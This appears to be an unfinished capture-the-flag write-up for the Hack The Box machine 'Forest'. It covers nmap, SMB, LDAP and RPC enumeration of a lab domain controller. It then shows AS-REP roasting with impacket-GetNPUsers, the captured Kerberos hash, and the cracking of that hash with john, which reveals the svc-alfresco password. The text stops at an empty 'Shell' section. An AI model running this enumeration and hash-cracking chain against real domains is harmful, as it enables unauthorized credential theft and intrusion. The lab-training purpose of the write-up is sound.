---
title: HTB Forest
author: kei5uke
draft: true
description: Writeup for HTB Forest
tags:
  - windows
  - writeup
---
# Enumeration
```
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-11-19 15:15:52Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf       .NET Message Framing
47001/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc        Microsoft Windows RPC
49665/tcp open  msrpc        Microsoft Windows RPC
49666/tcp open  msrpc        Microsoft Windows RPC
49668/tcp open  msrpc        Microsoft Windows RPC
49670/tcp open  msrpc        Microsoft Windows RPC
49676/tcp open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
49677/tcp open  msrpc        Microsoft Windows RPC
49683/tcp open  msrpc        Microsoft Windows RPC
49698/tcp open  msrpc        Microsoft Windows RPC
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery:
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: FOREST
|   NetBIOS computer name: FOREST\x00
|   Domain name: htb.local
|   Forest name: htb.local
|   FQDN: FOREST.htb.local
|_  System time: 2026-11-19T07:16:45-08:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
|_clock-skew: mean: 2h46m50s, deviation: 4h37m10s, median: 6m49s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-11-19T15:16:42
|_  start_date: 2026-11-19T15:12:43

```
# Services
### DNS p53
```

```

### SMB 145
```
smbclient -L ////10.129.102.222 -U anonymous
Password for [WORKGROUP\anonymous]:
session setup failed: NT_STATUS_LOGON_FAILURE


smbclient -L ////10.129.102.222                              
Password for [WORKGROUP\root]:
Anonymous login successful

	Sharename       Type      Comment
	---------       ----      -------
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.102.222 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

### LDAP 3268
```
ldapsearch -x -H ldap://10.129.102.222 -b "dc=htb,dc=local" > ldap_output1.txt

 cat ldap_output2.txt | grep 'userPrincipalName: ' | cut -d " " -f2 > ~/forest/users.txt

```
Got list of users from LDAP
### mc-nmf 9389
```

```
### CME
```
crackmapexec winrm 10.129.104.186 -u users.txt -p '' 

crackmapexec smb 10.129.104.186 -u users.txt -d 'htb.local' -p ''
```
Nothing interesting
### RPC 445
```
rpcclient -U "" -N 10.129.106.91

enumdomusers
```

Put the users in the userlist file and:
```
cat users_rpcc.txt | while read line
do
impacket-GetNPUsers -dc-ip 10.129.106.91 -no-pass htb/$line
done

...
[*] Getting TGT for svc-alfresco
$krb5asrep$23$svc-alfresco@HTB:95beb11cbf36c73afe1ee521f3a93b77$5718caf2ec022dcd2bc2fa4e0a7eaf
d87f02d825fbab366d1ac3b06266be30ddabeead9902140cc68c48c906782fabab260462111ccc49e010b95f36c43583b0af818014143d67761d32947615786b9113b86341c08757d98de2b277bdeb869d73a3835c9e97fff83d97f1dea6
e35b7cd6ec3d9d5c8bc7fd7c96375fba4b2736ab22766a5c0ad646ca74cd5daa1b1f986e9a8fff0d6852ebd8b1632eb6060a99ce06b8b527718a8de28171d8fd9e493e37beffb8f012e9bffc9868a1d7005dfe71e92687b130130e70b8bc
5a7971ec9d7c1679a3bf5bedf2c1126494121cc2ca
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies
...

john svc-alfresco-hash --wordlist=/usr/share/wordlists/rockyou.txt

s3rvice          ($krb5asrep$23$svc-alfresco@HTB.LOCAL)
```

# Shell
